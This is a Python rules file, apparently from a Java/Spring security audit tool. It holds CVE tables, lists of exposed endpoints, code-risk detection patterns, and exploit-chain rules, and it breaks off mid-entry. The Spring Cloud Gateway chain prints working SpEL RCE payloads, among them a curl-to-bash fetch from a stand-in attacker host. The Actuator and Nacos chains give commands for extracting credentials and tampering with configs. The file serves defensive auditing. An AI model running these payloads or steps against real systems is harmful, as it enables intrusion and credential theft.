"""
规则定义 —— 已知库前缀、CVE 数据库、框架组件检测模式

所有规则集中管理，方便扩展和维护。
"""

# ============================================================
# 已知第三方库前缀数据库
# 格式: "包前缀": "库名称"
# ============================================================
KNOWN_LIBRARY_PREFIXES = {
    # ===== Spring 生态 =====
    "org.springframework": "Spring Framework",
    "org.springframework.boot": "Spring Boot",
    "org.springframework.cloud": "Spring Cloud",
    "org.springframework.security": "Spring Security",

    # ===== Alibaba 生态 =====
    "com.alibaba.cloud": "Alibaba Cloud",
    "com.alibaba.nacos": "Alibaba Nacos",
    "com.alibaba.spring": "Alibaba Spring",

    # ===== Google =====
    "com.google": "Google Guava",
    "com.google.common": "Google Guava Commons",
    "com.google.errorprone": "Google Error Prone",
    "com.google.j2objc": "Google J2ObjC",
    "com.google.thirdparty": "Google ThirdParty",

    # ===== Apache 生态 =====
    "org.apache": "Apache Commons",
    "org.apache.catalina": "Apache Tomcat",
    "org.apache.coyote": "Apache Tomcat Connector",
    "org.apache.tomcat": "Apache Tomcat",
    "org.apache.el": "Apache EL",
    "org.apache.http": "Apache HttpClient",
    "org.apache.naming": "Apache Naming",
    "org.apache.logging": "Apache Log4j",
    "org.apache.httpcomponents": "Apache HttpComponents",

    # ===== Netty =====
    "io.netty": "Netty",

    # ===== Reactor =====
    "reactor": "Project Reactor",
    "reactor.core": "Reactor Core",
    "reactor.netty": "Reactor Netty",
    "reactor.util": "Reactor Utils",

    # ===== RxJava =====
    "rx": "RxJava",
    "io.reactivex": "RxJava",

    # ===== Netflix OSS =====
    "com.netflix": "Netflix OSS",
    "com.netflix.client": "Netflix Client",
    "com.netflix.ribbon": "Netflix Ribbon",
    "com.netflix.servo": "Netflix Servo",
    "com.netflix.util": "Netflix Utils",
    "com.netflix.hystrix": "Netflix Hystrix",
    "com.netflix.archaius": "Netflix Archaius",

    # ===== Jackson =====
    "com.fasterxml": "Jackson",

    # ===== 日志 =====
    "org.slf4j": "SLF4J",
    "ch.qos.logback": "Logback",
    "org.jboss.logging": "JBoss Logging",

    # ===== Hibernate =====
    "org.hibernate": "Hibernate",
    "org.hibernate.validator": "Hibernate Validator",

    # ===== 其他常见库 =====
    "org.yaml.snakeyaml": "SnakeYAML",
    "org.bouncycastle": "BouncyCastle",
    "org.aopalliance": "AOP Alliance",
    "org.HdrHistogram": "HDR Histogram",
    "io.prometheus": "Prometheus Client",
    "io.micrometer": "Micrometer",
    "org.checkerframework": "Checker Framework",
    "org.reactivestreams": "Reactive Streams",
    "com.stoyanr.evictor": "Evictor",
    "org.LatencyUtils": "LatencyUtils",
    "com.thoughtworks": "ThoughtWorks",
    "org.codehaus": "Codehaus",
    "org.objectweb": "ObjectWeb ASM",
    "org.objenesis": "Objenesis",
    "org.mockito": "Mockito",
    "org.junit": "JUnit",
    "org.testng": "TestNG",
    "org.assertj": "AssertJ",
    "org.hamcrest": "Hamcrest",
    "org.openjdk": "OpenJDK",
    "net.sf": "SourceForge",
    "net.bytebuddy": "ByteBuddy",
    "net.jcip": "JCIP Annotations",

    # ===== javax / jakarta =====
    "javax.annotation": "JSR-305 Annotations",
    "javax.el": "Java EL",
    "javax.inject": "JSR-330 Inject",
    "javax.servlet": "Java Servlet API",
    "javax.validation": "Java Validation API",
    "javax.websocket": "Java WebSocket API",
    "javax.ws.rs": "JAX-RS",
    "jakarta.annotation": "Jakarta Annotations",
    "jakarta.validation": "Jakarta Validation",

    # ===== 标准组织 =====
    "org.w3c": "W3C DOM",
    "org.xml": "XML APIs",
    "org.ietf": "IETF",
    "org.omg": "OMG CORBA",

    # ===== 反编译产物 =====
    "defpackage": "反编译默认包",
}

# ============================================================
# JDK 内置包前缀
# ============================================================
JDK_PREFIXES = [
    "java.", "javax.", "jdk.", "sun.", "com.sun.",
    "org.ietf.", "org.omg.", "org.w3c.", "org.xml.",
]

# ============================================================
# 库特征关键词 (用于辅助判定 UNKNOWN 包不是项目代码)
# ============================================================
LIBRARY_KEYWORDS = [
    'checker', 'qual', 'annotation', 'el', 'spi',
    'util', 'internal', 'loader', 'archive', 'jar',
    'data', 'jni', 'parser', 'auth', 'naming',
]

# ============================================================
# 嵌入式 CVE 数据库
# 格式: (组件标识, 版本范围, CVE编号, 描述, 严重程度)
# ============================================================
EMBEDDED_CVE_DB = [
    # -- Spring Cloud Gateway --
    ("spring-cloud-gateway-server", "<3.1.2",
     "CVE-2022-22947", "Spring Cloud Gateway Actuator SpEL 表达式注入导致 RCE", "CRITICAL"),
    ("spring-cloud-gateway-server", "<3.0.8",
     "CVE-2022-22947", "Spring Cloud Gateway Actuator SpEL 表达式注入导致 RCE", "CRITICAL"),

    # -- Spring Boot / Framework --
    ("spring-boot", ">=2.6.0,<2.6.6",
     "CVE-2022-22965", "Spring4Shell - Spring Framework RCE（数据绑定漏洞）", "CRITICAL"),
    ("spring-boot", ">=2.5.0,<2.5.12",
     "CVE-2022-22965", "Spring4Shell - Spring Framework RCE（数据绑定漏洞）", "CRITICAL"),

    # -- Spring Cloud Function --
    ("spring-cloud-function", ">=3.1.0,<=3.2.2",
     "CVE-2022-22963", "Spring Cloud Function SpEL 注入导致 RCE", "CRITICAL"),

    # -- Nacos --
    ("nacos-client", "<1.4.2",
     "CVE-2021-29441", "Nacos 未授权访问漏洞", "HIGH"),
    ("nacos-client", "<1.4.6",
     "CVE-2023-31446", "Nacos 反序列化漏洞导致 RCE", "HIGH"),

    # -- SnakeYAML --
    ("snakeyaml", "<2.0",
     "CVE-2022-1471", "SnakeYAML 反序列化任意代码执行", "CRITICAL"),
    ("snakeyaml", "<1.33",
     "CVE-2022-25857", "SnakeYAML Billion Laughs DoS 攻击", "HIGH"),
    ("snakeyaml", "<2.0",
     "CVE-2022-38752", "SnakeYAML 栈溢出 DoS 攻击", "MEDIUM"),

    # -- Jackson --
    ("jackson-databind", "<2.12.7",
     "CVE-2020-36518", "Jackson-databind 深度嵌套对象 DoS 攻击", "HIGH"),
    ("jackson-databind", "<2.13.4",
     "CVE-2022-42003", "Jackson-databind 原生反序列化 DoS 攻击", "HIGH"),

    # -- Tomcat --
    ("tomcat-embed-core", "<9.0.62",
     "CVE-2022-22965", "Tomcat 配合 Spring4Shell 实现 RCE", "CRITICAL"),
    ("tomcat-embed-core", "<9.0.58",
     "CVE-2022-23181", "Tomcat 本地权限提升", "MEDIUM"),

    # -- Commons IO --
    ("commons-io", ">=2.0,<2.7",
     "CVE-2021-29425", "Apache Commons IO 路径遍历漏洞", "MEDIUM"),
    ("commons-io", "<2.11.0",
     "CVE-2024-47554", "Apache Commons IO 非受控递归 DoS 攻击", "MEDIUM"),

    # -- Logback --
    ("logback-core", "<1.2.11",
     "CVE-2021-42550", "Logback 远程代码执行漏洞", "HIGH"),
    ("logback-classic", "<1.2.11",
     "CVE-2021-42550", "Logback 远程代码执行漏洞", "HIGH"),

    # -- Spring Security --
    ("spring-security-crypto", "<5.6.4",
     "CVE-2022-22978", "Spring Security 授权绕过漏洞", "HIGH"),

    # -- HttpClient --
    ("httpclient", "<4.5.14",
     "CVE-2020-13956", "Apache HttpClient 请求伪造", "MEDIUM"),

    # -- Netty --
    ("netty-codec-http", "<4.1.77",
     "CVE-2022-24823", "Netty HTTP 请求走私漏洞", "HIGH"),
    ("netty-common", "<4.1.77",
     "CVE-2021-37136", "Netty Bzip2 解压 DoS 漏洞", "HIGH"),
    ("netty-common", "<4.1.77",
     "CVE-2021-37137", "Netty Snappy 解压 DoS 漏洞", "HIGH"),

    # -- Guava --
    ("guava", ">=11.0,<30.0",
     "CVE-2020-8908", "Guava 临时目录权限绕过", "LOW"),
    ("guava", "<32.0.0",
     "CVE-2023-2976", "Guava 临时文件信息泄露", "MEDIUM"),

    # -- Spring 其他模块 --
    ("spring-expression", "<5.3.17",
     "CVE-2022-22950", "Spring Expression DoS 漏洞", "MEDIUM"),
    ("spring-web", "<5.3.16",
     "CVE-2022-22950", "Spring Web DoS 漏洞", "MEDIUM"),
    ("spring-webflux", "<5.3.16",
     "CVE-2022-22950", "Spring WebFlux DoS 漏洞", "MEDIUM"),
    ("spring-beans", "<5.3.17",
     "CVE-2022-22970", "Spring Framework DoS 漏洞", "MEDIUM"),

    # -- 其他 --
    ("hibernate-validator", "<6.2.3",
     "CVE-2021-23036", "Hibernate Validator EL 注入漏洞", "MEDIUM"),
    ("bcprov-jdk15on", "<1.69",
     "CVE-2020-28052", "BouncyCastle 密码绕过漏洞", "HIGH"),
    ("archaius-core", "<0.7.7",
     "CVE-2023-31097", "Archaius 配置注入漏洞", "MEDIUM"),
]

# ============================================================
# Spring Boot Actuator 内置端点 (2.6.x)
# 当 management.endpoints.web.exposure.include="*" 时，以下端点全部暴露
# ============================================================
ACTUATOR_ENDPOINTS = [
    ("/actuator",           "GET",  "Actuator 端点列表（入口）",        "HIGH"),
    ("/actuator/auditevents","GET",  "审计事件信息",                    "MEDIUM"),
    ("/actuator/beans",     "GET",  "Spring Bean 完整列表",            "MEDIUM"),
    ("/actuator/caches",    "GET",  "缓存信息",                        "LOW"),
    ("/actuator/conditions","GET",  "自动配置条件评估（暴露安全配置状态）", "MEDIUM"),
    ("/actuator/configprops","GET", "所有 @ConfigurationProperties 注入值", "HIGH"),
    ("/actuator/env",       "GET",  "环境变量与系统属性（含密码/密钥）",  "CRITICAL"),
    ("/actuator/flyway",    "GET",  "Flyway 数据库迁移信息",            "LOW"),
    ("/actuator/health",    "GET",  "健康检查（含依赖组件状态）",         "LOW"),
    ("/actuator/health/**", "GET",  "健康检查详细信息",                  "MEDIUM"),
    ("/actuator/heapdump",  "GET",  "JVM 堆内存完整转储（含运行时密码）",  "CRITICAL"),
    ("/actuator/httptrace", "GET",  "HTTP 请求追踪（含请求头/Token）",   "HIGH"),
    ("/actuator/info",      "GET",  "应用基本信息",                     "LOW"),
    ("/actuator/integrationgraph","GET","Spring Integration 图",       "LOW"),
    ("/actuator/loggers",   "GET",  "日志级别配置（可被修改）",          "MEDIUM"),
    ("/actuator/loggers",   "POST", "修改日志级别",                     "MEDIUM"),
    ("/actuator/liquibase", "GET",  "Liquibase 数据库迁移信息",         "LOW"),
    ("/actuator/metrics",   "GET",  "应用指标数据",                     "MEDIUM"),
    ("/actuator/mappings",  "GET",  "所有 URL 映射（暴露隐藏端点）",      "HIGH"),
    ("/actuator/scheduledtasks","GET","定时任务列表",                   "LOW"),
    ("/actuator/sessions",  "GET",  "Spring Session 用户会话信息",      "MEDIUM"),
    ("/actuator/shutdown",  "POST", "远程关闭应用",                     "CRITICAL"),
    ("/actuator/threaddump","GET",  "线程堆栈转储（含代码路径/SQL）",    "MEDIUM"),
]

# Spring Cloud Gateway 特定 Actuator 端点
GATEWAY_ACTUATOR_ENDPOINTS = [
    ("/actuator/gateway/routes",             "GET",    "查看所有 Gateway 路由",            "HIGH"),
    ("/actuator/gateway/routes/{id}",        "POST",   "创建新路由（CVE-2022-22947 利用点）", "CRITICAL"),
    ("/actuator/gateway/routes/{id}",        "DELETE", "删除指定路由",                     "MEDIUM"),
    ("/actuator/gateway/routes/{id}",        "GET",    "查看指定路由详情",                  "MEDIUM"),
    ("/actuator/gateway/routes/{id}/combinedfilters","GET","查看路由的组合过滤器",        "LOW"),
    ("/actuator/gateway/routefilters",       "GET",    "查看可用的路由过滤器",             "MEDIUM"),
    ("/actuator/gateway/globalfilters",      "GET",    "查看全局过滤器",                   "MEDIUM"),
    ("/actuator/gateway/refresh",            "POST",   "刷新路由缓存（CVE-2022-22947 触发点）", "CRITICAL"),
]

# Nacos 内置 API
NACOS_API_ENDPOINTS = [
    ("/nacos/v1/cs/configs",              "GET",    "获取配置（未授权）",     "HIGH"),
    ("/nacos/v1/cs/configs",              "POST",   "发布/修改配置（未授权）", "CRITICAL"),
    ("/nacos/v1/cs/configs",              "DELETE", "删除配置（未授权）",     "CRITICAL"),
    ("/nacos/v1/ns/service/list",         "GET",    "服务列表",             "MEDIUM"),
    ("/nacos/v1/ns/instance",             "POST",   "注册服务实例",          "MEDIUM"),
    ("/nacos/v1/ns/instance/list",        "GET",    "实例列表",             "MEDIUM"),
    ("/nacos/v1/auth/users",              "GET",    "用户列表",             "MEDIUM"),
]


# ============================================================
# 框架组件检测模式
# 每种组件定义：注解、implements、extends、imports、正则模式
# ============================================================
FRAMEWORK_PATTERNS = {
    # --- Spring Boot 核心 ---
    "spring_boot_app": {
        "annotations": ["SpringBootApplication"],
        "description": "Spring Boot 主应用入口",
        "risk": "INFO",
    },
    "configuration": {
        "annotations": ["Configuration", "SpringBootConfiguration"],
        "description": "Spring 配置类",
        "risk": "INFO",
    },
    "bean_definition": {
        "annotations": ["Bean"],
        "description": "Bean 定义（方法级）",
        "risk": "INFO",
    },

    # --- Web 层 ---
    "rest_controller": {
        "annotations": ["RestController", "Controller"],
        "description": "Web 控制器（对外暴露 HTTP 接口）",
        "risk": "MEDIUM",
    },
    "request_mapping": {
        "annotations": ["RequestMapping", "GetMapping", "PostMapping",
                        "PutMapping", "DeleteMapping", "PatchMapping"],
        "description": "请求映射（HTTP 端点定义）",
        "risk": "MEDIUM",
    },

    # --- 过滤器 / 拦截器 ---
    "filter": {
        "annotations": ["WebFilter", "Filter"],
        "implements": ["Filter", "javax.servlet.Filter", "jakarta.servlet.Filter"],
        "description": "请求过滤器（流量拦截）",
        "risk": "MEDIUM",
    },
    "interceptor": {
        "implements": ["HandlerInterceptor", "MethodInterceptor"],
        "description": "请求拦截器",
        "risk": "MEDIUM",
    },
    "gateway_filter": {
        "implements": ["GatewayFilter", "GlobalFilter"],
        "description": "Gateway 全局过滤器（流量控制）",
        "risk": "HIGH",
    },

    # --- 服务层 ---
    "service": {
        "annotations": ["Service"],
        "description": "业务服务层",
        "risk": "INFO",
    },
    "repository": {
        "annotations": ["Repository"],
        "description": "数据访问层",
        "risk": "INFO",
    },
    "component": {
        "annotations": ["Component"],
        "description": "通用 Spring 组件",
        "risk": "INFO",
    },

    # --- 服务发现 / 远程调用 ---
    "enable_discovery": {
        "annotations": ["EnableDiscoveryClient"],
        "description": "服务发现客户端（向注册中心注册）",
        "risk": "MEDIUM",
    },
    "enable_feign": {
        "annotations": ["EnableFeignClients"],
        "description": "Feign 声明式 HTTP 客户端",
        "risk": "LOW",
    },

    # --- 熔断 / 限流 ---
    "enable_hystrix": {
        "annotations": ["EnableHystrix", "EnableCircuitBreaker"],
        "description": "Hystrix 熔断器",
        "risk": "LOW",
    },

    # --- Actuator ---
    "actuator_endpoint": {
        "extends": ["AbstractEndpoint", "AbstractWebEndpoint"],
        "annotations": ["Endpoint", "WebEndpoint", "RestControllerEndpoint"],
        "description": "自定义 Actuator 端点（可能泄漏敏感信息）",
        "risk": "HIGH",
    },

    # --- 事件 ---
    "event_listener": {
        "annotations": ["EventListener"],
        "implements": ["ApplicationListener"],
        "description": "Spring 事件监听器",
        "risk": "LOW",
    },

    # --- 定时任务 ---
    "scheduled": {
        "annotations": ["Scheduled", "EnableScheduling"],
        "description": "定时任务",
        "risk": "LOW",
    },

    # --- 异常处理 ---
    "exception_handler": {
        "annotations": ["ControllerAdvice", "RestControllerAdvice", "ExceptionHandler"],
        "description": "全局异常处理器",
        "risk": "LOW",
    },

    # --- 安全风险模式 ---
    "jndi_lookup": {
        "imports": ["javax.naming.InitialContext", "javax.naming.Context"],
        "description": "JNDI 查询（Log4Shell 利用向量）",
        "risk": "HIGH",
    },
    "spel_expression": {
        "imports": ["org.springframework.expression.spel.standard.SpelExpressionParser",
                     "org.springframework.expression.ExpressionParser"],
        "description": "SpEL 表达式解析（注入风险）",
        "risk": "HIGH",
    },
    "script_engine": {
        "imports": ["javax.script.ScriptEngine", "javax.script.ScriptEngineManager"],
        "description": "Java 脚本引擎（代码注入风险）",
        "risk": "HIGH",
    },
    "runtime_exec": {
        "patterns": [r'Runtime\.getRuntime\(\)\.exec\('],
        "description": "本地命令执行",
        "risk": "CRITICAL",
    },
    "process_builder": {
        "patterns": [r'new\s+ProcessBuilder', r'ProcessBuilder\('],
        "description": "进程创建",
        "risk": "HIGH",
    },
    "reflection": {
        "imports": ["java.lang.reflect.Method", "java.lang.reflect.Field",
                     "java.lang.reflect.Constructor"],
        "description": "Java 反射调用（动态代码执行）",
        "risk": "MEDIUM",
    },
    "serialization": {
        "implements": ["Serializable", "Externalizable"],
        "imports": ["java.io.ObjectInputStream", "java.io.ObjectOutputStream"],
        "description": "Java 序列化相关",
        "risk": "MEDIUM",
    },
    "xxe_parser": {
        "imports": ["javax.xml.parsers.DocumentBuilder",
                     "javax.xml.parsers.SAXParser",
                     "org.xml.sax.XMLReader"],
        "description": "XML 解析器（XXE 风险）",
        "risk": "MEDIUM",
    },
    "file_upload": {
        "imports": ["org.springframework.web.multipart.MultipartFile",
                     "javax.servlet.http.Part"],
        "description": "文件上传处理",
        "risk": "MEDIUM",
    },
    "file_operation": {
        "patterns": [r'new\s+FileInputStream', r'new\s+FileOutputStream',
                     r'new\s+FileReader', r'new\s+FileWriter'],
        "description": "文件读写操作",
        "risk": "MEDIUM",
    },
}

# ============================================================
# 攻击利用链规则库
# ============================================================
# 每条规则定义了一个攻击链的先决条件和检测逻辑。
# check_type:
#   "cve_match"      - 检查是否有匹配的 CVE
#   "config_issue"   - 检查配置中是否有某类风险
#   "component"      - 检查是否检测到某类运行时组件
#   "library"        - 检查是否包含某第三方库
#   "heuristic"      - 基于启发式规则判断
# ============================================================
EXPLOIT_CHAIN_RULES = [
    # ============================================================
    # Chain 1: Spring Cloud Gateway SpEL 注入 → RCE (CVE-2022-22947)
    # ============================================================
    {
        "id": "chain-gateway-spel-rce",
        "name": "Spring Cloud Gateway SpEL 表达式注入远程代码执行",
        "severity": "CRITICAL",
        "category": "RCE",
        "description": (
            "攻击者利用 Spring Cloud Gateway Actuator 端点的 SpEL 表达式注入漏洞，"
            "通过创建包含恶意 SpEL 表达式的路由并刷新，实现远程代码执行。"
            "该漏洞影响 Spring Cloud Gateway 3.1.0/3.0.7 以下版本，CVSS 评分 10.0。"
        ),
        "prerequisites": [
            {
                "name": "Spring Cloud Gateway 存在 CVE-2022-22947 漏洞",
                "check_type": "cve_match",
                "check_value": "CVE-2022-22947",
                "detail_if_met": "已确认 Spring Cloud Gateway 受该漏洞影响的版本",
                "detail_if_not": "未检测到受影响的 Spring Cloud Gateway 版本",
            },
            {
                "name": "Gateway Actuator 端点已启用",
                "check_type": "config_issue",
                "check_keyword": "Gateway Actuator",
                "detail_if_met": "配置确认 management.endpoint.gateway.enabled=true，攻击者可以创建和刷新路由",
                "detail_if_not": "Gateway Actuator 端点未启用或已禁用，攻击面缩小",
            },
            {
                "name": "Actuator 端点对外暴露",
                "check_type": "config_issue",
                "check_keyword": "端点暴露",
                "detail_if_met": "Actuator 所有端点对外开放 (/actuator/**)，攻击者可以访问 /actuator/gateway/routes",
                "detail_if_not": "Actuator 端点未完全暴露，但个别端点可能仍可访问",
            },
            {
                "name": "Spring Cloud Gateway 作为 API 网关运行",
                "check_type": "library",
                "check_value": "spring-cloud-gateway",
                "detail_if_met": "项目依赖 spring-cloud-gateway-server，确认为网关应用",
                "detail_if_not": "项目不包含 Spring Cloud Gateway，此攻击链不适用",
            },
        ],
        "exploit_steps": [
            "1. 确认 Actuator 端点可访问: GET /actuator",
            "2. 查看当前路由列表: GET /actuator/gateway/routes",
            "3. 创建包含 SpEL 表达式的恶意路由: POST /actuator/gateway/routes/test",
            '   请求体: {"id":"test","filters":[{"name":"AddResponseHeader","args":{"name":"X-Result","value":"#{T(java.lang.Runtime).getRuntime().exec(\'命令\')}"}}],"uri":"http://example.com"}',
            "4. 刷新路由以触发 SpEL 执行: POST /actuator/gateway/refresh",
            "5. 删除恶意路由以清理痕迹: DELETE /actuator/gateway/routes/test",
        ],
        "exploit_detail": (
            "**核心利用原理**\n\n"
            "Spring Cloud Gateway 的 AddResponseHeader 过滤器在解析 args 参数时，"
            "会使用 Spring Expression Language (SpEL) 对 `#{...}` 包裹的表达式求值。\n\n"
            "攻击者通过 POST 请求向 `/actuator/gateway/routes/{id}` 端点提交包含 SpEL 表达式的路由定义，"
            "然后通过 `/actuator/gateway/refresh` 触发路由加载，SpEL 表达式即被执行。\n\n"
            "**常用 SpEL Payload**:\n\n"
            "```\n"
            "#{T(java.lang.Runtime).getRuntime().exec('curl http://attacker.com/shell.sh|bash')}\n"
            "#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec('whoami').getInputStream()))}\n"
            "#{T(org.springframework.cglib.core.ReflectUtils).defineClass('Malicious',T(org.springframework.util.Base64Utils).decodeFromString('base64class'),new javax.management.loading.MLet(new java.net.URL[0],T(java.lang.Thread).currentThread().getContextClassLoader()))}\n"
            "```\n\n"
            "**回显方式**:\n"
            "- 无回显: 使用 DNSLog、curl 外带数据\n"
            "- 有回显: 设置响应头 AddResponseHeader，在刷新路由后 GET 对应路由获取执行结果\n"
        ),
        "mitigation": (
            "1. **升级 Spring Cloud Gateway**: 升级到 3.1.2+ 或 3.0.8+\n"
            "2. **限制 Actuator 端点**: `management.endpoints.web.exposure.include: health,info`\n"
            "3. **禁用 Gateway Actuator**: `management.endpoint.gateway.enabled: false`\n"
            "4. **添加认证**: 为 Actuator 端点添加 Spring Security 认证\n"
            "5. **网络层隔离**: 通过防火墙/IP白名单限制 Actuator 端口的访问来源"
        ),
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2022-22947",
            "https://spring.io/blog/2022/03/01/cve-2022-22947-spel-expression-injection-in-spring-cloud-gateway",
            "https://github.com/spring-cloud/spring-cloud-gateway/issues/2731",
        ],
    },

    # ============================================================
    # Chain 2: Actuator 信息泄露 → 凭证窃取
    # ============================================================
    {
        "id": "chain-actuator-info-leak",
        "name": "Actuator 端点信息泄露 → 凭证窃取与横向移动",
        "severity": "HIGH",
        "category": "INFO_LEAK",
        "description": (
            "攻击者通过暴露的 Actuator 端点获取环境变量、配置属性、堆内存信息，"
            "从中提取数据库密码、API 密钥、加密盐值等敏感凭证，进而横向移动到其他系统。"
        ),
        "prerequisites": [
            {
                "name": "Actuator 端点对外暴露",
                "check_type": "config_issue",
                "check_keyword": "端点暴露",
                "detail_if_met": "Actuator 所有端点开放，攻击者可访问 /actuator/env, /actuator/configprops, /actuator/heapdump",
                "detail_if_not": "Actuator 端点未完全暴露",
            },
            {
                "name": "未配置 Actuator 认证",
                "check_type": "config_issue",
                "check_keyword": "Actuator 端点已暴露且未发现安全配置",
                "detail_if_met": "未检测到 Spring Security 或其他认证机制保护 Actuator",
                "detail_if_not": "已配置安全保护",
            },
            {
                "name": "存在敏感配置信息",
                "check_type": "heuristic",
                "detail_if_met": "应用中可能包含数据库连接、Redis、消息队列等配置，Actuator 可暴露这些信息",
                "detail_if_not": "",
            },
        ],
        "exploit_steps": [
            "1. 获取所有暴露的端点: GET /actuator",
            "2. 读取环境变量 (含密码): GET /actuator/env",
            "3. 查看配置属性: GET /actuator/configprops",
            "4. 下载堆内存转储 (含运行时数据): GET /actuator/heapdump",
            "5. 使用 Eclipse Memory Analyzer 或 jhat 分析 heapdump 提取凭证",
            "6. 使用提取的凭证访问数据库、Redis、配置中心等内部服务",
        ],
        "exploit_detail": (
            "**信息泄露映射表**\n\n"
            "| 端点 | 泄露内容 | 攻击价值 |\n"
            "|------|----------|----------|\n"
            "| `/actuator/env` | 环境变量、系统属性 | 数据库密码、API密钥、密钥管理服务地址 |\n"
            "| `/actuator/configprops` | @ConfigurationProperties 注入值 | 业务配置、第三方服务凭据 |\n"
            "| `/actuator/heapdump` | JVM 堆内存完整转储 | 所有运行时数据，包括 Spring Security 用户密码 |\n"
            "| `/actuator/mappings` | 所有 URL 映射 | 发现隐藏的 API 端点 |\n"
            "| `/actuator/beans` | Spring Bean 列表 | 了解应用架构和使用的组件 |\n"
            "| `/actuator/threaddump` | 线程堆栈 | 代码执行路径、SQL 语句 |\n"
            "| `/actuator/conditions` | 自动配置条件 | 哪些安全配置生效/未生效 |\n\n"
            "**Heapdump 分析技巧**:\n"
            "- 使用 `strings heapdump | grep -E '(password|secret|key|token|jdbc)'` 快速提取\n"
            "- 使用 MAT (Memory Analyzer Tool) 的 OQL 查询: `SELECT * FROM java.util.Hashtable$Entry`\n"
        ),
        "mitigation": (
            "1. 限制暴露端点: `management.endpoints.web.exposure.include: health,info`\n"
            "2. 添加 Actuator 认证: 配置 Spring Security 保护 /actuator/** 路径\n"
            "3. 敏感配置加密: 使用 Jasypt 或 Spring Cloud Config 加密敏感属性\n"
            "4. 网络隔离: Actuator 端口与管理网段绑定，不暴露到公网"
        ),
        "references": [
            "https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html",
            "https://blog.frankel.ch/spring-boot-actuator-security/",
        ],
    },

    # ============================================================
    # Chain 3: Nacos 未授权访问 → 配置篡改 → 应用控制
    # ============================================================
    {
        "id": "chain-nacos-unauth",
        "name": "Nacos 未授权访问 → 配置篡改与服务控制",
        "severity": "HIGH",
        "category": "PRIV_ESC",
        "description": (
            "Nacos 作为配置中心和服务发现组件，若未启用认证，攻击者可读取和篡改应用配置。"
            "通过修改数据库连接、Redis 地址等配置，攻击者可以劫持应用流量或获取敏感数据。"
            "如果应用使用了 Spring Cloud Gateway 动态路由且路由配置存储在 Nacos 中，"
            "攻击者可通过修改路由配置实现 SpEL 注入 RCE。"
        ),
        "prerequisites": [
            {
                "name": "使用 Nacos 作为配置中心或服务发现",
                "check_type": "library",
                "check_value": "nacos",
                "detail_if_met": "项目依赖 Nacos 客户端，通过 Nacos 进行配置管理和服务发现",
                "detail_if_not": "项目不使用 Nacos",
            },
            {
                "name": "Nacos 未配置认证信息",
                "check_type": "heuristic",
                "detail_if_met": "配置文件中未发现 Nacos username/password 配置，默认无认证",
                "detail_if_not": "",
            },
            {
                "name": "Nacos 服务端口可访问",
                "check_type": "heuristic",
                "detail_if_met": "Nacos 默认端口 8848，需确认是否暴露",
                "detail_if_not": "",
            },
        ],
        "exploit_steps": [
            "1. 访问 Nacos 控制台: http://nacos-server:8848/nacos/",
            "2. 查看配置列表: GET /nacos/v1/cs/configs?dataId=&group=&pageNo=1&pageSize=100",
            "3. 读取关键配置: GET /nacos/v1/cs/configs?dataId=application.yaml&group=DEFAULT_GROUP",
            "4. 提取数据库密码、Redis 密码等凭证",
            "5. 篡改配置: POST /nacos/v1/cs/configs 修改数据源指向攻击者控制的服务器",
            "6. (如果存在 Gateway 动态路由) 修改路由配置注入 SpEL 表达式实现 RCE",
            "7. 获取服务列表: GET /nacos/v1/ns/service/list 发现更多攻击目标",
        ],
        "exploit_detail": (
            "**Nacos 未授权访问的攻击扩展**\n\n"
            "1. **配置窃取**: 直接读取所有 dataId 的配置内容\n"
            "   - `curl 'http://nacos:8848/nacos/v1/cs/configs?dataId=application.yaml&group=DEFAULT_GROUP'`\n\n"
            "2. **配置篡改 → 数据库劫持**:\n"
            "   - 修改 JDBC URL 指向攻击者的假数据库服务器，捕获所有数据库流量\n"
            "   - 修改 Redis 地址为攻击者服务器，获取缓存数据\n\n"
            "3. **Gateway 动态路由 RCE**:\n"
            "   如果应用使用 Nacos 存储 Gateway 路由配置:\n"
            "   - 修改路由配置，添加包含 SpEL 表达式的 AddResponseHeader 过滤器\n"
            "   - Spring Cloud Gateway 自动刷新路由时触发 SpEL 执行\n\n"
            "4. **服务注册劫持**:\n"
            "   - 注册恶意的服务实例到 Nacos\n"
            "   - 当其他服务通过 Feign/Ribbon 调用时，流量被劫持到攻击者服务器\n\n"
            "**API 端点速查**:\n"
            "```\n"
            "GET  /nacos/v1/cs/configs          # 获取配置\n"
            "POST /nacos/v1/cs/configs          # 发布配置\n"
            "DELETE /nacos/v1/cs/configs        # 删除配置\n"
            "GET  /nacos/v1/ns/service/list     # 服务列表\n"
            "POST /nacos/v1/ns/instance         # 注册实例\n"
            "GET  /nacos/v1/auth/users          # 用户列表 (若开启认证)\n"
            "```\n"
        ),
        "mitigation": (
            "1. 启用 Nacos 认证: 配置 `nacos.core.auth.enabled=true`\n"
            "2. 修改默认密钥: 更改 `nacos.core.auth.default.token.secret.key`\n"
            "3. 配置命名空间隔离: 使用 namespace 隔离不同环境\n"
            "4. 客户端配置认证凭据:\n"
            "   ```yaml\n"
            "   spring.cloud.nacos.config.username: nacos\n"
            "   spring.cloud.nacos.config.password: <强密码>\n"
            "   ```\n"
            "5. 升级 Nacos 至最新版本修复已知漏洞"
        ),
        "references": [
            "https://nacos.io/docs/latest/guide/user/auth/",
            "https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-29441",
        ],
    },

    # ============================================================
    # Chain 4: Spring4Shell (CVE-2022-22965)
    # ============================================================
    {
        "id": "chain-spring4shell",
        "name": "Spring4Shell 远程代码执行 (CVE-2022-22965)",
        "severity": "CRITICAL",
        "category": "RCE",
        "description": (
            "Spring Framework 的数据绑定机制存在漏洞，攻击者通过构造特殊的 HTTP 请求参数，"
            "可以修改 Tomcat 的 AccessLogValve 配置，将 JSP Webshell 写入日志文件，实现远程代码执行。"
        ),
        "prerequisites": [
            {
                "name": "Spring Framework 存在 CVE-2022-22965 漏洞",
                "check_type": "cve_match",
                "check_value": "CVE-2022-22965",
                "detail_if_met": "Spring Framework 版本在受影响范围内",
                "detail_if_not": "Spring 版本不受影响或已修复",
            },
            {
                "name": "使用 Tomcat 作为嵌入式容器",
                "check_type": "library",
                "check_value": "tomcat",
                "detail_if_met": "应用使用 Tomcat 嵌入式容器",
                "detail_if_not": "使用非 Tomcat 容器 (Undertow/Jetty)",
            },
            {
                "name": "JDK 版本 >= 9",
                "check_type": "heuristic",
                "detail_if_met": "JDK 9+ 引入了 Module 系统，使 AccessLogValve 的 ClassLoader 可被访问",
                "detail_if_not": "JDK 8 及以下不受此漏洞影响",
            },
            {
